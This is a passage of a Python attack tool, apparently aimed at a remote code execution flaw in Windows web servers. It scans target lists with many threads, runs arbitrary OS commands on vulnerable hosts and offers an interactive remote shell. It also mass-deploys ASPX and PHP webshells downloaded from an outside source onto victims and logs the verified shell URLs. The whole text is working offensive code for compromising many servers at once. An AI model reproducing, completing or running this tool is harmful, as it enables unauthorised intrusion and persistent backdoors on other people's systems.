            aspx_name = _rand_name(".aspx")
            php_name = _rand_name(".php")
            ar = download_shell(url, aspx_url, aspx_name, wdir, 30)
            if ar:
                su = url.rstrip("/") + f"/{aspx_name}?c=whoami"
                r["aspx"] = su
                save_result(su, SHELLS_ASPX)
            pr = download_shell(url, php_url, php_name, wdir, 30)
            if pr:
                su = url.rstrip("/") + f"/{php_name}?c=whoami"
                r["php"] = su
                save_result(su, SHELLS_PHP)
            a_mark = "[bold red]\u2713[/bold red]" if r["aspx"] else "[dim]\u2717[/dim]"
            p_mark = "[bold red]\u2713[/bold red]" if r["php"] else "[dim]\u2717[/dim]"
            w_str = f"  whoami=[cyan]{r['whoami']}[/cyan]" if r["whoami"] else ""
            line = f"  [bold red]\U0001f480[/bold red] {url}  [green]{machine}[/green]{w_str}  ASPX {a_mark}  PHP {p_mark}"
            if r["aspx"]:
                line += f"\n     [red]{r['aspx']}[/red]"
            if r["php"]:
                line += f"\n     [red]{r['php']}[/red]"
            with write_lock:
                console.print(line)
        except Exception:
            with counter_lock:
                skip_n += 1
        return r

    console.print("[bold cyan]\u2b22[/bold cyan]  Scan + Deploy\n")

    with Progress(
        SpinnerColumn(), TextColumn("[progress.description]{task.description}"),
        BarColumn(), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
        TextColumn("{task.completed}/{task.total}"), TimeElapsedColumn(), console=console,
    ) as progress:
        task = progress.add_task("[cyan]Working...", total=total)
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {executor.submit(_scan_and_deploy, t): t for t in targets}
            for future in as_completed(futures):
                try:
                    r = future.result()
                    if r["aspx"]:
                        shells.append(r["aspx"])
                    if r["php"]:
                        shells.append(r["php"])
                except Exception:
                    pass
                progress.advance(task)

    console.print()
    t = Table(title=f"[bold red]{SIGNATURE} \u2500 Results[/bold red]", box=box.ROUNDED)
    t.add_column("", style="bold", width=22)
    t.add_column("", justify="right", width=8)
    t.add_row("Scanned", str(total))
    t.add_row("[bold red]Vulnerable[/bold red]", f"[bold red]{vuln_n}[/bold red]")
    t.add_row("[bold red]RCE (whoami)[/bold red]", f"[bold red]{rce_n}[/bold red]")
    aspx_n = sum(1 for s in shells if ".aspx" in s)
    php_n = sum(1 for s in shells if ".php" in s)
    t.add_row("[bold red]ASPX Shells[/bold red]", f"[bold red]{aspx_n}[/bold red]")
    t.add_row("[bold red]PHP Shells[/bold red]", f"[bold red]{php_n}[/bold red]")
    t.add_row("Patched", str(patched_n), style="green")
    console.print(t)

    if shells:
        console.print(f"\n[bold green]\U0001f480 Verified Shells ({len(shells)}):[/bold green]")
        for s in shells:
            console.print(f"  [red]{s}[/red]")

    console.print(f"\n[dim]{SHELLS_ASPX}  |  {SHELLS_PHP}  |  {RCE_FILE}  |  {RESULTS_FILE}[/dim]")


def mode_deploy_single(url, aspx_url=None, php_url=None):
    console.print(f"[bold yellow]Target:[/bold yellow] {url}\n")

    with console.status("[cyan]Detecting...[/cyan]"):
        ok, machine, wdir = try_detect(url, 20)
    if not ok:
        console.print("[red]Target not vulnerable[/red]")
        return

    console.print(f"[bold red]\U0001f480 Vulnerable[/bold red]  machine:[green]{machine}[/green]")

    with console.status("[cyan]whoami...[/cyan]"):
        whoami = exec_cmd(url, "whoami", 25, wdir=wdir)
    if whoami and whoami != "[PATCHED]":
        console.print(f"[cyan]whoami:[/cyan] {whoami.strip()}")
        save_result(f"{url} | {whoami.strip()}", RCE_FILE)

    for dl_url, tname, label in [(aspx_url, _rand_name(".aspx"), "ASPX"), (php_url, _rand_name(".php"), "PHP")]:
        if not dl_url:
            continue
        with console.status(f"[cyan]{label} deploy...[/cyan]"):
            result = download_shell(url, dl_url, tname, wdir, 30)
        shell_url = url.rstrip("/") + "/" + tname
        if result:
            console.print(f"[bold green]\u2713 {label}:[/bold green] {shell_url}?c=whoami \u2192 [green]{result}[/green]")
            sf = SHELLS_PHP if tname.endswith(".php") else SHELLS_ASPX
            save_result(f"{shell_url}?c=whoami", sf)
        else:
            console.print(f"[red]\u2717 {label} failed[/red]")


def mode_exec(url, cmd):
    console.print(f"[bold yellow]Target:[/bold yellow] {url}")
    console.print(f"[bold yellow]Command:[/bold yellow] {cmd}\n")
    with console.status("[cyan]Executing...[/cyan]"):
        result = exec_cmd(url, cmd)
    if result is None:
        console.print("[red]No output \u2014 target may not be vulnerable or WinSxS path not found[/red]")
    elif result == "[PATCHED]":
        console.print("[green]Target is PATCHED (HTTP 400)[/green]")
    else:
        console.print(f"[bold green]Output:[/bold green]\n{result}")


def mode_shell_upload(url, name="nx.aspx", dl_url=None):
    console.print(f"[bold yellow]Target:[/bold yellow] {url}")
    console.print(f"[bold yellow]Shell:[/bold yellow] {name}")
    if dl_url:
        console.print(f"[bold yellow]Download:[/bold yellow] {dl_url}")
    console.print()

    with console.status("[cyan]Verifying target...[/cyan]"):
        ok, machine, wdir = try_detect(url)
    if not ok:
        console.print("[red]Target not vulnerable or unreachable[/red]")
        return

    console.print(f"[bold red]\U0001f480 Vulnerable[/bold red]  machine:[green]{machine}[/green]\n")

    shell_url = url.rstrip("/") + "/" + name
    with console.status("[cyan]Uploading shell...[/cyan]"):
        verify = upload_shell(url, name, wdir=wdir, dl_url=dl_url)
    if verify:
        console.print(f"[bold green]\u2713 Shell verified:[/bold green] {shell_url}?c=whoami")
        console.print(f"[bold green]\u2713 Hostname:[/bold green] {verify}")
    else:
        console.print(f"[red]Shell upload failed or not verified:[/red] {shell_url}?c=whoami")


def mode_interactive(url):
    console.print(f"[bold yellow]Target:[/bold yellow] {url}")
    console.print("[dim]Commands: type any OS command | 'upload' = drop webshell | 'exit' = quit[/dim]\n")

    with console.status("[cyan]Verifying target...[/cyan]"):
        ok, machine, wdir = try_detect(url)
    if not ok:
        if machine == "patched":
            console.print("[green]Target is PATCHED (HTTP 400)[/green]")
        else:
            console.print("[red]Target not vulnerable or unreachable[/red]")
        return
    console.print(f"[bold red]\U0001f480 RCE confirmed[/bold red]  machine:[green]{machine}[/green]  winsxs:[dim]{wdir}[/dim]\n")

    while True:
        try:
            cmd = console.input("[bold red]NxD\u276f [/bold red]")
        except (EOFError, KeyboardInterrupt):
            console.print()
            break
        cmd = cmd.strip()
        if not cmd:
            continue
        if cmd.lower() in ("exit", "quit"):
            break
        if cmd.lower() == "upload":
            name = console.input("[yellow]Shell filename (nx.aspx): [/yellow]").strip() or "nx.aspx"
            mode_shell_upload(url, name)
            continue

        with console.status("[cyan]Executing...[/cyan]"):
            result = exec_cmd(url, cmd)
        if result is None:
            console.print("[red]No output[/red]\n")
        elif result == "[PATCHED]":
            console.print("[green]Target is PATCHED[/green]")
            break
        else:
            console.print(result)
            console.print()


def main():
    show_banner()
    console.print()

    if "-t" in sys.argv or "--target" in sys.argv:
        idx = sys.argv.index("-t") if "-t" in sys.argv else sys.argv.index("--target")
        if idx + 1 >= len(sys.argv):
            console.print("[red]-t requires a URL[/red]")
            sys.exit(1)
        url = normalize_url(sys.argv[idx + 1])

        if "-c" in sys.argv:
            ci = sys.argv.index("-c")
            if ci + 1 < len(sys.argv):
                mode_exec(url, sys.argv[ci + 1])
            else:
                console.print("[red]-c requires a command[/red]")

        elif "--deploy" in sys.argv:
            aspx_url = php_url = None
            for a, k in [("--aspx", "aspx"), ("--php", "php")]:
                if a in sys.argv:
                    ai = sys.argv.index(a)
                    if ai + 1 < len(sys.argv):
                        if k == "aspx":
                            aspx_url = sys.argv[ai + 1]
                        else:
                            php_url = sys.argv[ai + 1]
            if not aspx_url and not php_url:
                src = Prompt.ask("[bold yellow]\U0001f310 Shell source[/bold yellow]", default=DEFAULT_SRC)
                aspx_url = src.rstrip("/") + "/NxD.aspx"
                php_url = src.rstrip("/") + "/NxD.php"
            mode_deploy_single(url, aspx_url, php_url)

        else:
            mode_interactive(url)

        console.print(f"\n[dim]{SIGNATURE}[/dim]")
        return

    positional = []
    flags = set()
    flag_vals = {}
    raw = sys.argv[1:]
    i = 0
    while i < len(raw):
        a = raw[i]
        if a in ("-c", "--aspx", "--php"):
            if i + 1 < len(raw):
                flag_vals[a] = raw[i + 1]
                i += 2
                continue
        elif a.startswith("--"):
            flags.add(a)
            i += 1
            continue
        positional.append(a)
        i += 1

    if "-c" in flag_vals:
        tf = positional[0] if positional else Prompt.ask("[bold yellow]\U0001f4cb Target list[/bold yellow]")
        th = int(positional[1]) if len(positional) >= 2 and positional[1].isdigit() else 50
        mode_mass_exec(tf, flag_vals["-c"], th)
        console.print(f"\n[dim]{SIGNATURE}[/dim]")
        return

    if "--scan" in flags:
        tf = positional[0] if positional else Prompt.ask("[bold yellow]\U0001f4cb Target list[/bold yellow]")
        th = int(positional[1]) if len(positional) >= 2 and positional[1].isdigit() else 50
        mode_scan(tf, th)
        console.print(f"\n[dim]{SIGNATURE}[/dim]")
        return

    target_file = positional[0] if positional else None
    if not target_file:
        target_file = Prompt.ask("[bold yellow]\U0001f4cb Target list[/bold yellow]")

    threads = None
    if len(positional) >= 2 and positional[1].isdigit():
        threads = int(positional[1])
    if threads is None:
        threads = IntPrompt.ask("[bold yellow]\u26a1 Threads[/bold yellow]", default=50)

    aspx_url = flag_vals.get("--aspx")
    php_url = flag_vals.get("--php")

    if not aspx_url and not php_url:
        console.print(f"\n  [bold yellow]\U0001f517 Shell Source:[/bold yellow]  [cyan]{DEFAULT_SRC}[/cyan]")
        console.print(f"     ASPX [red]\u2192[/red] {DEFAULT_SRC}/NxD.aspx  [dim]\u2192 Nx_??.aspx (random)[/dim]")
        console.print(f"     PHP  [red]\u2192[/red] {DEFAULT_SRC}/NxD.php   [dim]\u2192 Nx_??.php (random)[/dim]\n")

        if Confirm.ask("  [bold yellow]Use default shells?[/bold yellow]", default=True):
            aspx_url = DEFAULT_SRC + "/NxD.aspx"
            php_url = DEFAULT_SRC + "/NxD.php"
        else:
            shell_src = Prompt.ask("  [bold yellow]Shell source URL[/bold yellow]")
            console.print(f"\n  [bold red]\u26a0  Custom shells MUST contain '{SIGNATURE}' in the page for verification![/bold red]\n")
            aspx_url = shell_src.rstrip("/") + "/NxD.aspx"
            php_url = shell_src.rstrip("/") + "/NxD.php"

    console.print()
    t = Table(show_header=False, box=box.SIMPLE, padding=(0, 2))
    t.add_column(style="bold yellow", width=14)
    t.add_column()
    t.add_row("Targets", target_file)
    t.add_row("Threads", str(threads))
    t.add_row("ASPX", aspx_url or "none")
    t.add_row("PHP", php_url or "none")
    t.add_row("Output", f"{SHELLS_ASPX}  |  {SHELLS_PHP}  |  {RCE_FILE}")
    console.print(t)
    console.print()

    auto_yes = "--yes" in flags or "-y" in flags
    if not auto_yes:
        if not Confirm.ask("  [bold red]\U0001f680 Launch?[/bold red]", default=True):
            console.print("[yellow]Aborted.[/yellow]")
            return

    console.print()
    mode_full_deploy(target_file, aspx_url, php_url, threads)
    console.print(f"\n[dim]{SIGNATURE}[/dim]")


if __name__ == "__main__":
    main()
